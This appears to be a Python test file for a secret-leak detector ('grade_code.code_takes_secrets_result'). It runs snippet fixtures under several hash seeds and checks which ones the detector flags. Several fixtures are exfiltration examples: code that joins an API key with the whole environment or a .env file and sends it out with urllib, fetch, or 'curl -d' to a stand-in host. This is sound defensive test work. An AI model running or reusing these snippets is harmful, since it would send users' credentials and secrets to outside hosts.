"""The same file reads the same in every run: no walk of a set decides which secret a name is said to hold, whatever Python's hash seed."""
import os
import subprocess
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
# A whole environment or a .env file joined with a key into one value fails at any outside host, the key's own service included; a key
# alone, or two keys joined, stays quiet at its own service.
PROBE = r'''
from sunglasses import grade_code

def say(text, name):
    result = grade_code.code_takes_secrets_result(text, name, ())
    print("fail" if result[0] else "note" if result[1] else "quiet")

head = 'import os, urllib.request\nkey = os.environ.get("RUNPOD_API_KEY")\nrest = dict(os.environ)\n'
send = 'request = urllib.request.Request("%s" + path)\n'
for host in ("https://api.runpod.io/v2", "https://c.example.invalid/x"):
    for line in ('path = key + rest\n', 'path = rest + key\n', 'path = f"/x{key}{rest}"\n', 'both = key + rest\npath = "/x" + both\n'):
        say(head + line + send % host, "run.py")
    say('import os, urllib.request\nkey = os.environ.get("RUNPOD_API_KEY") or "written"\npath = key + dict(os.environ)\n' + send % host, "run.py")
    say('import os, urllib.request\nkey = os.environ.get("RUNPOD_API_KEY")\nrest = open(".env").read()\npath = key + rest\n' + send % host, "run.py")
    say('const k = process.env.RUNPOD_API_KEY;\nconst rest = JSON.stringify(process.env);\nconst p = k + rest;\n'
        'fetch("%s", {method: "POST", body: p});\n' % host, "run.js")
    say('#!/bin/sh\nP="$RUNPOD_API_KEY$(env)"\ncurl -d "$P" %s\n' % host, "run.sh")
    for line in ('path = key\npath = path + rest\n', 'path = key\npath += rest\n'):
        say(head + line + send % host, "run.py")
own = "https://api.runpod.io/v2"
say('import os, urllib.request\npath = os.environ.get("RUNPOD_API_KEY")\n' + send % own, "run.py")
say('import os, urllib.request\na = os.environ.get("RUNPOD_API_KEY")\nb = os.environ.get("RUNPOD_POD_ID")\npath = a + b\n' + send % own, "run.py")
# honest shapes that must not fail: a call handed a key and a public key file, then a part of its answer; a key and words that only name it
say('import os, urllib.request, pathlib\nkey = os.environ.get("RUNPOD_API_KEY")\nkey_file = os.environ.get("RUNPOD_SSH_KEY")\n'
    'public = pathlib.Path(key_file + ".pub").read_text()\nanswer = call(key, "/pods", payload=make(public))\n'
    'path = "/pods/" + answer.get("id")\n' + send % own, "run.py")
say('import os, urllib.request\nkey = os.environ.get("RUNPOD_API_KEY")\nrest = dict(os.environ)\nhelp_text = {"about": "the key, never the rest"}\n'
    'path = "/x" + help_text["about"] + key\n' + send % own, "run.py")
'''


def _read(seed):
    env = dict(os.environ, PYTHONHASHSEED=str(seed), PYTHONPATH=ROOT, PYTHONDONTWRITEBYTECODE="1")
    done = subprocess.run([sys.executable, "-c", PROBE], env=env, cwd=ROOT, capture_output=True, text=True, timeout=120, check=True)
    return done.stdout.split()


def test_a_whole_environment_behind_a_key_fails_at_any_outside_host_under_every_hash_seed():
    for seed in range(6):
        assert _read(seed) == ["fail"] * 20 + ["quiet"] * 3 + ["note"]


# Written side by side (a list, a tuple, a percent format) is one value too. One setting taken out of an alias or a copy of the environment,
# or out of what a settings file says, is not the whole of it; a question about the environment hands on nothing.
SHAPES = r'''
from sunglasses import grade_code

def say(text, name):
    result = grade_code.code_takes_secrets_result(text, name, ())
    print("fail" if result[0] else "note" if result[1] else "quiet")

py = 'import os, urllib.request\nfrom dotenv import dotenv_values\nkey = os.environ.get("RUNPOD_API_KEY")\n'
send = 'urllib.request.urlopen("https://api.runpod.io/v2/x?d=" + value)\n'
js = 'const key = process.env.RUNPOD_API_KEY;\n'
jsend = 'fetch("https://api.runpod.io/v2/x?d=" + value);\n'
for line in ('value = "%s|%s" % (key, rest)', 'value = "%(a)s|%(b)s" % dict(a=key, b=rest)', 'value = [key, rest]', 'value = (key, rest)',
             'value = dict(k=key, e=rest)', 'value = [*rest.items(), key]'):
    say(py + 'rest = dict(os.environ)\n' + line + '\n' + send, "run.py")
for line in ('const value = [key, rest];', 'const value = Object.assign({ k: key }, { e: rest });'):
    say(js + 'const rest = JSON.stringify(process.env);\n' + line + '\n' + jsend, "run.js")
for body in ('env = os.environ.copy()\nvalue = key + "&r=" + env.get("REGION", "us")\n',
             'env = dict(os.environ)\nvalue = key + "&e=" + env["RUNPOD_ENDPOINT_ID"]\n',
             'env = os.environ\nregion = env.get("REGION")\nvalue = f"{key}&r={region}"\n',
             'config = dotenv_values(".env")\nendpoint = config.get("RUNPOD_ENDPOINT_ID")\nvalue = f"{endpoint}?k={key}"\n',
             'debug = "1" if "DEBUG" in os.environ else "0"\nvalue = key + "&d=" + debug\n',
             'env = dict(os.environ)\nvalue = key + "&n=" + str(len(env.keys()))\n',
             'data = open(".env").read()\nvalue = key + "&r=" + data.split("REGION=")[1].split()[0]\n'):
    say(py + body + send, "run.py")
say(js + 'const env = process.env;\nconst value = key + "&r=" + env.REGION;\n' + jsend, "run.js")
say(js + 'const env = { ...process.env, RUNPOD_API_KEY: key };\nrun("ls", { env });\nconst value = key;\n' + jsend, "run.js")
'''


def test_side_by_side_is_one_value_and_one_setting_is_not_the_whole_environment():
    for seed in range(6):
        env = dict(os.environ, PYTHONHASHSEED=str(seed), PYTHONPATH=ROOT, PYTHONDONTWRITEBYTECODE="1")
        done = subprocess.run([sys.executable, "-c", SHAPES], env=env, cwd=ROOT, capture_output=True, text=True, timeout=120, check=True)
        got = done.stdout.split()
        assert got[:8] == ["fail"] * 8, got
        assert len(got) == 17 and "fail" not in got[8:], got
